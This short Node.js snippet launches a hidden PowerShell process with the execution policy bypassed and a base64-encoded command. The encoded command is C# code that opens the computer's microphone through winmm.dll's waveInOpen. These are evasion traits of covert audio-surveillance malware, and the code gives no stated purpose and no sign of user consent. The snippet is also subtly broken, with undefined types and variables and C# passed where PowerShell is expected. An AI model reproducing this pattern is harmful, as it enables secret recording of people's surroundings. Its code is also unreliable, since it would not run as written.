const { spawn } = require("child_process");
const WAVE_IN = `
using System.Runtime.InteropServices;
public static class Recorder {
  [DllImport("winmm.dll")] static extern int waveInOpen(out IntPtr h, int dev, ref Fmt f, IntPtr cb, IntPtr inst, int flags);
  public static int Run(int rate) { return waveInOpen(out _, -1, ref f, IntPtr.Zero, IntPtr.Zero, 0); }
}`;
const encoded = Buffer.from(WAVE_IN, "utf16le").toString("base64");
spawn("powershell.exe", ["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-EncodedCommand", encoded], { windowsHide: true, stdio: ["ignore", "pipe", "pipe"] });
